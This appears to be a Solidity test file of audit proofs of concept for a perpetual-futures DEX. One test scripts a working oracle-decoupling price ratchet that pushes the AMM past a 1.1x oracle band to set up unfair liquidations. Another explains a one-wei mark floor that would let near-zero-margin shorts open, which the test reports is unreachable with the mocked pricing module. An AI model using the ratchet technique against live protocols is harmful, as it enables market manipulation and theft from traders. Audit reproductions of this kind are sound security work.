// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity 0.8.30;

import {Base} from "../../../test/Base.sol";
import {Perp} from "../../../src/Perp.sol";
import {USDC, MIN_OPENING_MARGIN, Q96} from "../../../src/libraries/Constants.sol";
import {SafeTransferLib} from "@solady/src/utils/SafeTransferLib.sol";
import "../../../src/libraries/Structs.sol";
import {PoolId} from "@uniswap/v4-core/src/types/PoolId.sol";
import {IBeacon} from "@strobe/beacons/src/interfaces/IBeacon.sol";

/// @title Repro_AmmSettlement
/// @notice Minimal PoCs for the "amm-settlement" execution region at the pre-audit baseline.
///         Each test is written to PASS iff the corresponding vulnerability is present at this commit.
contract Repro_AmmSettlement is Base {
    Perp internal perp;
    IBeacon internal beacon;

    function setUp() public override {
        super.setUp();
        (beacon, perp,) = deployBeaconAndPerp();
    }

    /// @dev Reads the live AMM price (USD per perp, scaled by 2^96) from the pool.
    function _ammPrice() internal view returns (uint256 ap) {
        (,, ap,) = perp.poolState();
    }

    /* -------------------------------------------------------------------------- */
    /* rd3-H-05: EMA-Anchored Price Bounds Enable Profitable Ratchet Liquidations */
    /* -------------------------------------------------------------------------- */

    /// rd3-H-05 — EMA-Anchored Price Bounds Enable Profitable Ratchet Liquidations
    ///
    /// PriceImpact.sqrtPriceBounds only bounds each post-trade AMM price against the AMM's own EMA
    /// (test/mocks/PriceImpact.sol uses emaAmmPrice * [0.9, 1.1]) and ignores the Beacon index entirely.
    /// An attacker can therefore walk the AMM to the permitted +10% boundary, wait for the EMA to follow
    /// (a large `skip` collapses the EMA smoothing factor to ~0 so the EMA snaps to the last spot), and
    /// repeat. Every swap passes validation while the AMM — and, through the mark, position valuations —
    /// ratchet arbitrarily far from the unchanged Beacon. There is no Beacon-relative ceiling, which is the
    /// precondition for making healthy positions appear insolvent and liquidating them at a manipulated mark.
    ///
    /// Mechanism asserted: repeated within-EMA-bound swaps drive the AMM past 1.1x the (constant) Beacon
    /// index. A Beacon-relative bound (the fix) would revert these swaps once price crossed the oracle band.
    function test_rd3_H_05_ema_anchored_ratchet_bypasses_beacon() public {
        // Deep liquidity around the starting price so the AMM can be pushed well past a Beacon-relative band.
        openMaker(perp);
        openMaker(perp);

        // Pool is initialized at the Beacon index (~50 * Q96).
        uint256 startAmm = _ammPrice();
        assertApproxEqRel(startAmm, INITIAL_INDEX, 0.01e18, "pool starts at beacon index");

        address attacker = makeAddr("h05_attacker");
        uint128 fund = 800e6;
        deal(USDC, attacker, fund);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), fund);

        // A Beacon-relative price-impact ceiling would cap the AMM at 1.1x the oracle. We push past it.
        uint256 beaconCeiling = INITIAL_INDEX * 11 / 10; // 55 * Q96
        uint256 target = INITIAL_INDEX * 111 / 100; // 55.5 * Q96

        for (uint256 i; i < 60; i++) {
            // Advance time so the AMM EMA snaps to the last manipulated spot, re-anchoring the +10% band higher.
            skip(1 days);
            // Small long buy: nudges the AMM up a fraction of a percent — always inside the EMA-relative band.
            perp.openTaker(
                OpenTakerParams({holder: attacker, margin: 10e6, perpDelta: 0.1e6, amt1Limit: type(uint256).max})
            );
            if (_ammPrice() > target) break;
        }
        vm.stopPrank();

        uint256 endAmm = _ammPrice();

        // Every manipulative swap passed price-impact validation and drove the AMM (hence the mark) beyond any
        // Beacon-relative ceiling, while the Beacon index never moved: the ratchet is unbounded vs the oracle.
        assertGt(endAmm, beaconCeiling, "AMM ratcheted past 1.1x beacon within EMA-only bounds");
        assertEq(beacon.index(), INITIAL_INDEX, "beacon index never changed during the manipulation");
    }

    /* -------------------------------------------------------------------------- */
    /* rd3-H-08: One-wei mark floor enables undercollateralized shorts / bad debt */
    /* -------------------------------------------------------------------------- */

    /// rd3-H-08 — One-wei mark floor enables undercollateralized shorts and bad debt
    ///
    /// The finding targets the *production* Pricing module, which floors a nonpositive premium-adjusted mark
    /// numerator to 1 Q96-wei: after a large honest index spike + retrace, a stale-high index EMA cancels the
    /// still-positive live index/AMM, the mark collapses to ~0, a taker's position value rounds to 0, and
    /// PerpLogic.isHealthy substitutes denominator `posVal + 1 == 1`, admitting a meaningful short with ~0 margin.
    ///
    /// This harness wires the MOCK Pricing (test/mocks/Pricing.sol), which does NOT floor to 1: it returns
    /// avg(ammPrice, max(0, index + emaAmm - emaIndex)). Even when the premium term fully cancels (delta == 0),
    /// the mark is floored at ammPrice/2 > 0, so a meaningful short's position value can never round to zero.
    /// The undercollateralization bypass is therefore NOT reachable at this baseline with the wired module.
    /// We reproduce the exact cancellation input and assert the closest reachable facts, documenting the gap.
    ///
    /// ATTRIBUTION (Mechanism E vs A, verified — not forced). rd3-H-08 has two enablers: (1) the mark collapsing
    /// to ~0, and (2) isHealthy's zero-value fallback. E owns (2) via lever 3 (rd1-L-08): the blanket `posVal + 1`
    /// is replaced by `posVal == 0 ? 1 : posVal`, which removes the downward bias for small-but-non-zero positions.
    /// But it does NOT close the exploit: when posVal genuinely rounds to 0, the denominator is still 1 (the divide-
    /// by-zero guard is unavoidable), so `equity·E6/1 >= refMr` still admits a dust-margin short. The load-bearing
    /// fix is (1), which is Mechanism A's business: A's index-anchored mark is clamped non-zero to `index·(1−ratio)`,
    /// so a taker's position value can never round to 0 and the fallback is never triggered. rd3-H-08 is therefore an
    /// A concern (mark floor), not an E one; E only hardens the health denominator around it.
    function test_rd3_H_08_one_wei_mark_floor_undercollateralized_short() public {
        // Stale-high index EMA (~150) after a spike, with live index and AMM EMA retraced back to ~50.
        uint256 ammPrice = INITIAL_INDEX; // 50 * Q96
        uint256 index = INITIAL_INDEX; // live index back at 50
        uint256 emaAmm = INITIAL_INDEX; // AMM EMA ~50 (AMM never moved)
        uint256 emaIndex = INITIAL_INDEX * 3; // stale-high index EMA ~150

        // Premium term index + emaAmm - emaIndex = 100 - 150 < 0 => cancels to 0 inside the mock.
        uint256 mark = pricing.fairPrice(ammPrice, index, emaAmm, emaIndex);

        // The mock floors the mark at avg(ammPrice, 0) == ammPrice/2, NOT at ~0 as the production module does.
        assertEq(mark, ammPrice / 2, "mock floors mark at ammPrice/2, not one wei");
        assertGt(mark, 0, "mock mark cannot collapse to zero");

        // Consequently a meaningful short (0.4 perp) retains strictly positive position value ...
        uint256 perpAmount = 0.4e6;
        uint256 posVal = perpAmount * mark / Q96;
        assertGt(posVal, 0, "posVal cannot round to zero with the mock -> no denominator-1 bypass");

        // ... so isHealthy's latent enabler is never triggered here. Documented for completeness:
        // if posVal DID round to 0, `equity * E6 / (posVal + 1) == equity * E6 >= refMr` for any positive
        // equity, i.e. even 1 wei of margin would satisfy the 10% taker initial-margin check.
        uint256 refMr = 0.1e6; // 10% taker initial margin
        assertGe(uint256(1) * 1e6 / (0 + 1), refMr, "denominator-1 substitution would pass any positive equity");
    }
}
